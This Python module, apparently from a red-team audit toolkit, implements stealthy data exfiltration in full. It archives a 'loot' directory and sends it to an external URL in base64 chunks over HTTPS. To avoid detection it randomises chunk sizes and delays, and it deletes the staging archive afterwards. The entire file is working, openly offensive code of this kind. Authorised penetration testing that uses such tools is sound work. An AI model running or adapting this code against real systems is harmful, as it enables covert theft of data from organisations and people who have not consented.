"""
src/red_audit/scanners/egress.py - Stealth HTTPS Data Exfiltration
Optimized for: Raspberry Pi 5 | 16GB RAM
"""

__version__ = "1.0.0"

import base64
import random
import time
import zipfile
from pathlib import Path
from typing import Any
from urllib.parse import urlparse

import requests

from red_audit.utils.logger import log


class EgressScanner:
    """
    Worker Class: Egress Scanner (Spoke)
    Receives ALL configuration via function arguments or registry lookups.
    Zero hardcoded values - complete architectural compliance.
    """

    def __init__(self, target_url: str, output_dir: Path, chunk_size_kb: int,
                 jitter_percent: float, min_delay: float, max_delay: float,
                 config: dict[str, Any] | None = None) -> None:
        """
        Initialize with configuration from registry.
        """

        self.target_url = target_url
        self.output_dir = output_dir
        self.chunk_size_kb = chunk_size_kb
        self.jitter_percent = jitter_percent
        self.min_delay = min_delay
        self.max_delay = max_delay
        self.config = config or {}

    def _archive_loot(self, output_dir: Path) -> Path | None:
        """
        Compresses the loot directory into a single ZIP archive for exfiltration.
        """

        loot_dir = output_dir / "loot"
        archive_path = output_dir / "exfil_staging.zip"

        if not loot_dir.exists() or not any(loot_dir.iterdir()):
            log.warning("[-] Loot directory is empty or missing. Nothing to exfiltrate.")
            return None

        log.info("[*] Compressing loot directory for exfiltration...")
        try:
            with zipfile.ZipFile(archive_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for file_path in loot_dir.rglob('*'):
                    if file_path.is_file():

                        zipf.write(file_path, file_path.relative_to(loot_dir))

            archive_size_kb = archive_path.stat().st_size / 1024
            log.info(f"[+] Archive created at {archive_path} ({archive_size_kb:.2f} KB)")
            return archive_path
        except Exception as e:
            log.error(f"[-] Compression failed: {e}")
            return None

    def _validate_url(self, url: str) -> bool:
        """Validate that the target is a proper HTTPS URL."""
        parsed = urlparse(url)
        if parsed.scheme not in ('http', 'https'):
            log.error(f"[-] Invalid scheme: {parsed.scheme}")
            return False
        if not parsed.netloc:
            log.error(f"[-] Invalid netloc: {parsed.netloc}")
            return False
        return True

    def execute(self, dynamic_payload: dict[str, Any]) -> list[dict]:
        """
        Primary execution entry point.
        """

        findings: list[dict] = []

        target_url = dynamic_payload.get("target_url", self.target_url)
        output_dir = dynamic_payload.get("output_dir", self.output_dir)
        chunk_size_kb = dynamic_payload.get("chunk_size_kb", self.chunk_size_kb)
        jitter_percent = dynamic_payload.get("jitter_percent", self.jitter_percent)
        min_delay = dynamic_payload.get("min_delay", self.min_delay)
        max_delay = dynamic_payload.get("max_delay", self.max_delay)

        if not target_url:
            log.error("[-] No exfiltration URL provided. Check registry or arguments.")
            return findings

        if not self._validate_url(target_url):
            return findings

        archive_path = self._archive_loot(output_dir)
        if not archive_path:
            return findings

        base_chunk_size = chunk_size_kb * 1024
        total_size = archive_path.stat().st_size
        bytes_sent = 0
        chunk_index = 0

        log.info(f"[*] Initiating chunked HTTPS exfiltration to: {target_url}")

        try:
            with open(archive_path, "rb") as f:
                while bytes_sent < total_size:
                    current_chunk_size = int(base_chunk_size * random.uniform(1 - jitter_percent, 1 + jitter_percent))
                    chunk_data = f.read(current_chunk_size)

                    if not chunk_data:
                        break

                    encoded_payload = base64.b64encode(chunk_data).decode('utf-8')

                    payload = {
                        "filename": "exfil_staging.zip",
                        "chunk_index": chunk_index,
                        "data": encoded_payload,
                        "is_final": (bytes_sent + len(chunk_data)) >= total_size
                    }

                    success = False
                    retries = 0
                    max_retries = 5

                    while not success and retries < max_retries:
                        try:
                            response = requests.post(target_url, json=payload, timeout=15)
                            response.raise_for_status()
                            success = True
                        except Exception as e:
                            retries += 1
                            wait_time = (2 ** retries) + random.uniform(0, 1)
                            log.warning(f"[!] Chunk {chunk_index} failed ({e}). Retry {retries}/{max_retries} in {wait_time:.2f}s...")
                            time.sleep(wait_time)

                    if not success:
                        log.error(f"[-] Critical failure: Could not send chunk {chunk_index} after {max_retries} retries.")
                        break

                    bytes_sent += len(chunk_data)
                    chunk_index += 1

                    if bytes_sent < total_size:
                        sleep_time = random.uniform(min_delay, max_delay)
                        time.sleep(sleep_time)

                if bytes_sent >= total_size:
                    findings.append({
                        "title": "Successful Data Exfiltration via HTTPS",
                        "description": f"Successfully exfiltrated {total_size / 1024:.2f} KB of loot data to an external listener.",
                        "severity": "Critical",
                        "module": "egress",
                        "category": "Exfiltration",
                        "affected_object": target_url,
                        "evidence": f"Sent {chunk_index} randomized, Base64-encoded chunks over HTTPS.",
                        "mitre_attack_id": "T1048.003",
                        "mitre_attack_name": "Exfiltration Over Alternative Protocol: Exfiltration Over Symmetric Encrypted Non-C2 Protocol",
                        "raw_data": {"url": target_url, "total_chunks": chunk_index, "total_bytes": total_size}
                    })
                    log.info(f"[+] Exfiltration Complete! Sent {chunk_index} chunks.")
                else:
                    log.error("[!] Exfiltration incomplete: Some chunks could not be sent.")

        except Exception as e:
            log.error(f"[!] Exfiltration process failed: {e}")
        finally:
            if archive_path is not None and archive_path.exists():
                archive_path.unlink()
                log.debug("Cleaned up staging archive.")

        return findings


# --- Factory Function for Worker Creation ---

def create_egress_scanner(target_url: str, output_dir: Path, chunk_size_kb: int,
                          jitter_percent: float, min_delay: float, max_delay: float,
                          config: dict[str, Any] | None = None) -> EgressScanner:
    """
    Factory function for creating EgressScanner worker.
    """

    return EgressScanner(
        target_url=target_url,
        output_dir=output_dir,
        chunk_size_kb=chunk_size_kb,
        jitter_percent=jitter_percent,
        min_delay=min_delay,
        max_delay=max_delay,
        config=config or {}
    )
